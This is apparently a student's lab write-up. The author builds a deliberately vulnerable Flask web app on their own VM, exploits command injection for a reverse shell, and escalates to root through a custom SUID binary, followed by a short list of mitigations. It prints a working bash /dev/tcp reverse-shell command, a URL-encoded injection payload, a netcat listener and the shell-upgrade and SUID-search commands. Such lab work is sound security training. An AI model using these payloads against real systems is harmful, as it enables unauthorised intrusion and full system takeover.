## Web To root Escalation Lab 

In this lab, we will create a vulnerable web application that allows an attacker to gain a low-privilege shell and then escalate privileges to root through a local misconfiguration. 

## Step 1 : Set Up the Vulnerable Web Application
- Install Ubuntu or any Linux distribution on a virtual machine.
- Install a web server (e.g., Apache or Nginx) and a web programming language (e.g., PHP or Python). 
- Create a simple web application with a file upload feature that is vulnerable to Local File Inclusion (LFI) or Remote Code Execution (RCE).
- Ensure that the web application allows users to upload files without proper validation or sanitization. or user can inject commands through a vulnerable endpoint.
- **__this appication is built with python and flask__**. and is served with the help of **nginx**

__Demo of Vulnerable Web Application:__
![alt text](./materials/application.png)

## step2 : Checking the Vulnerability:
- Access the web application and try to upload a file with a malicious payload, this application is vulnerable to LFI, and RCE. 
- I execute a command in URL to read the /etc/passwd file which shows the system can be compromised. and can be reversed to get a low-privilege shell.
- I also tried to upload a file and try to read the file using the URL, which also shows that the application is vulnerable to LFI.

![alt text](./materials/RCE.png)
- I tried to get a reverse shell by uploading a URL payload, and it worked, giving me a shell access to the system.
- I tried to get a reverse shell by executing a normal command in the URL, but it didn't worked so i need to use URL encoding to execute the command properly.

- This is a reverse shell command that can be used to get a low-privilege shell, it contains a bash command that redirects the input and output to a remote server.
```bash
bash -i >& /dev/tcp/192.168.101.9/4444 0>&1
```
Which was encoded into following URL

```bash
http://localhost:8000/api/cmd?arg=bash%20-i%20%3E%26%20/dev/tcp/192.168.101.9/4444%200%3E%261 #change with your actual IP address in the URL
```
- I started a netcat listener on my local machine to catch the reverse shell.
```bash
nc -lvnp 4444
```
- After executing the above command in the URL, I got a reverse shell access to the system.
![alt text](./materials/revsh.png)

## step 3 : Getting a Low-Privilege Shell
- I serve the web application with a low previlage user, with sid and gid 33 in linux, which is the default user for `www-data` in ubuntu.
![alt text](./materials/www-data.png)
![alt text](./materials/low-prev.png)
we can see that the user is `www-data` is logged in with id 33 and gid 33. 
This user has limited privileges and cannot perform administrative tasks. 

## getting tty shell in reverse shell
- I used the following command to get a tty shell in the reverse shell.
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```
- This command uses Python to spawn a new shell, giving me a more interactive shell experience.

- exporting the TERM variable to xterm-256color to ensure proper terminal emulation.
```bash
export TERM=xterm-256color
```
`ctrl + z` to suspend the shell and then use `stty raw -echo` to set the terminal to raw mode, allowing for better control over input and output.
```bash
stty raw -echo
```
- Finally, I used `fg` to bring the suspended shell back to the foreground, giving me a fully functional tty shell.
```bash
fg
```
- setting the terminal size to match the local terminal.
```bash
stty size
```
![alt text](./materials/stty.png)
This terminal allow us more control over the shell, including the ability to use arrow keys for command history and other terminal features.

## step4 : searching for previlage escalation
- I searched for the local misconfiguration that can be exploited for privilege escalation.
- I search for SUID binaries that can be exploited to gain root access.
```bash
find / -perm -u=s -type f 2>/dev/null
```
![alt text](./materials/SUID.png)
- I found a SUID called `khola` which is a custom binary so it may have some vulnerabilities that can be exploited.
- I checked the permissions of the binary and found that it is owned by root and has SUID bit set.
```bash
ls -l /usr/bin/khola
``` 
- After I execute the binary, it gives me a shell with root privileges.
```bash
khola
```
![alt text](./materials/escalate.png)
- I checked the user id and found that I am now root.
```bash
id
```
![alt text](./materials/root.png)

Boom! I have successfully escalated privileges to root. 

## More misconfigurations that were found 
- Their was also a misconfigured sudo rights that can be exploited to gain root access.

![alt text](./materials/sudorc.png)
giving direct access to less and vim commands without password, which can be exploited to gain root access.

## 6. Fixing the Vulnerabilities & mitigations
 **Web Application Vulnerability**:

- Implement proper input validation and sanitization for file uploads.
- Use secure coding practices to prevent LFI and RCE vulnerabilities.
- Use a web application firewall (WAF) to filter out malicious requests.
    
**Privilege Escalation**:
- Remove or restrict SUID binaries that are not necessary for the system.
- Regularly audit and monitor system binaries for vulnerabilities.
- Implement least privilege principle by restricting user permissions and access rights.
